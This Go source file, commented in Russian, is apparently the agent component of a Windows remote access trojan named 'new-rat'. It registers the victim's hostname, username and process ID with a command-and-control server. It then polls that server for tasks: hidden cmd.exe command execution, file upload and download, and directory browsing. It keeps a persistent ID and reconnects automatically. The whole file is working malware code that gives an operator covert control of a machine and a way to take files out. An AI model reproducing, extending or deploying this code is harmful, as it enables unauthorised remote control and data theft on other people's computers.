//go:build windows

// Package agent — стадия 0/1: регистрация, опрос C2, выполнение команд.
package agent

import (
	"bytes"
	"context"
	"crypto/rand"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"log"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strings"
	"time"

	"github.com/P0leno/new-rat/agent/internal/c2"
	"github.com/P0leno/new-rat/agent/internal/sysinfo"
)

const pollInterval = 2 * time.Second

// Version — версия агента, заполняется при сборке (-ldflags).
var Version = "0.1.0-dev"

type Config struct {
	ServerURL string `json:"server_url"`
	Secret    string `json:"secret"`
}

type Agent struct {
	cf       Config
	client   *c2.Client
	id       string
	hostname string
	username string
}

// LoadConfig читает JSON-конфиг рядом с exe (или из $NEWRAT_CONFIG).
func LoadConfig() (Config, error) {
	path := os.Getenv("NEWRAT_CONFIG")
	if path == "" {
		exe, err := os.Executable()
		if err != nil {
			return Config{}, err
		}
		path = filepath.Join(filepath.Dir(exe), "config.json")
	}
	raw, err := os.ReadFile(path)
	if err != nil {
		return Config{}, err
	}
	var cf Config
	if err := json.Unmarshal(raw, &cf); err != nil {
		return Config{}, err
	}
	if cf.ServerURL == "" || cf.Secret == "" {
		return Config{}, errors.New("config: server_url/secret empty")
	}
	return cf, nil
}

// State хранится рядом с exe и переживает перезапуск.
type State struct {
	ID string `json:"id"`
}

func statePath() string {
	exe, err := os.Executable()
	if err != nil {
		exe = "."
	}
	return filepath.Join(filepath.Dir(exe), "state.dat")
}

func loadState() (State, error) {
	var s State
	raw, err := os.ReadFile(statePath())
	if err != nil {
		return s, err
	}
	return s, json.Unmarshal(raw, &s)
}

func saveState(s State) error {
	raw, _ := json.Marshal(s)
	return os.WriteFile(statePath(), raw, 0600)
}

func newID() string {
	b := make([]byte, 8)
	_, _ = rand.Read(b)
	return hex.EncodeToString(b)
}

// Run — точка входа агента.
func Run() error {
	cf, err := LoadConfig()
	if err != nil {
		return fmt.Errorf("config: %w", err)
	}
	a := &Agent{cf: cf, client: c2.New(cf.ServerURL, cf.Secret), hostname: sysinfo.Hostname(), username: sysinfo.Username()}

	st, err := loadState()
	if err == nil && st.ID != "" {
		a.id = st.ID
	} else {
		a.id = newID()
		_ = saveState(State{ID: a.id})
	}

	backoff := 2 * time.Second
	for {
		if err := a.session(); err == nil {
			backoff = 2 * time.Second
			continue
		} else {
			log.Printf("c2: %v (retry in %s)", err, backoff)
		}
		time.Sleep(backoff)
		if backoff < time.Minute {
			backoff *= 2
		}
	}
}

func (a *Agent) register() error {
	info := map[string]any{
		"id":       a.id,
		"hostname": a.hostname,
		"username": a.username,
		"os":       runtime.GOOS + "/" + runtime.GOARCH,
		"version":  Version,
		"pid":      os.Getpid(),
	}
	body, _ := json.Marshal(info)
	return a.client.PostJSON("/api/register", body, nil)
}

func (a *Agent) session() error {
	if err := a.register(); err != nil {
		return err
	}
	log.Printf("registered as %s", a.id)
	for {
		task, err := a.client.NextTask(a.id)
		if err != nil {
			return err
		}
		if task == nil {
			time.Sleep(pollInterval)
			continue
		}
		log.Printf("task %s: %s", task.ID, task.Cmd)
		a.handle(task)
	}
}

func (a *Agent) handle(t *c2.Task) {
	ctx, cancel := context.WithTimeout(context.Background(), 10*time.Minute)
	defer cancel()

	var payload any
	var herr error
	arg := t.Str()

	switch t.Cmd {
	case "shell":
		payload, herr = runShell(ctx, arg)
	case "info":
		payload = sysinfo.Collect()
	case "pwd":
		payload = sysinfo.Pwd(a.id)
	case "cd":
		_, herr = sysinfo.Chdir(arg)
		payload = sysinfo.Pwd(a.id)
	case "ls":
		payload, herr = listDir(arg)
	case "upload":
		name, data, err := parseUpload(t.Args)
		if err != nil {
			herr = err
		} else if herr = os.WriteFile(name, data, 0644); herr == nil {
			payload = fmt.Sprintf("saved %s (%d bytes)", name, len(data))
		}
	case "download":
		payload, herr = readFile(arg)
	default:
		herr = fmt.Errorf("unknown cmd %q", t.Cmd)
	}

	res := c2.Result{TaskID: t.ID}
	if herr != nil {
		res.Error = herr.Error()
	} else {
		res.Output = payload
	}
	if err := a.client.PostResult(res); err != nil {
		log.Printf("result %s: %v", t.ID, err)
	}
}

func runShell(ctx context.Context, command string) (string, error) {
	if command == "" {
		return "", errors.New("empty command")
	}
	cmd := exec.CommandContext(ctx, "cmd", "/C", command)
	cmd.SysProcAttr = hiddenAttr()
	var buf bytes.Buffer
	cmd.Stdout = &buf
	cmd.Stderr = &buf
	err := cmd.Run()
	out := buf.String()
	if len(out) > 64<<10 {
		out = out[len(out)-64<<10:]
	}
	return out, err
}

func listDir(dir string) ([]map[string]any, error) {
	if dir == "" {
		dir = "."
	}
	entries, err := os.ReadDir(dir)
	if err != nil {
		return nil, err
	}
	out := make([]map[string]any, 0, len(entries))
	for _, e := range entries {
		item := map[string]any{"name": e.Name(), "dir": e.IsDir()}
		if fi, err := e.Info(); err == nil {
			item["size"] = fi.Size()
		}
		out = append(out, item)
	}
	return out, nil
}

func parseUpload(args json.RawMessage) (string, []byte, error) {
	var pair []string
	if err := json.Unmarshal(args, &pair); err != nil || len(pair) < 2 {
		return "", nil, errors.New("upload: expected [filename, base64]")
	}
	data, err := base64.StdEncoding.DecodeString(strings.TrimSpace(pair[1]))
	if err != nil {
		return "", nil, fmt.Errorf("upload: bad base64: %w", err)
	}
	return pair[0], data, nil
}

func readFile(path string) (map[string]any, error) {
	data, err := os.ReadFile(path)
	if err != nil {
		return nil, err
	}
	if len(data) > 4<<20 {
		return nil, fmt.Errorf("file too big: %d bytes (limit 4 MiB)", len(data))
	}
	return map[string]any{
		"name": filepath.Base(path),
		"data": base64.StdEncoding.EncodeToString(data),
	}, nil
}
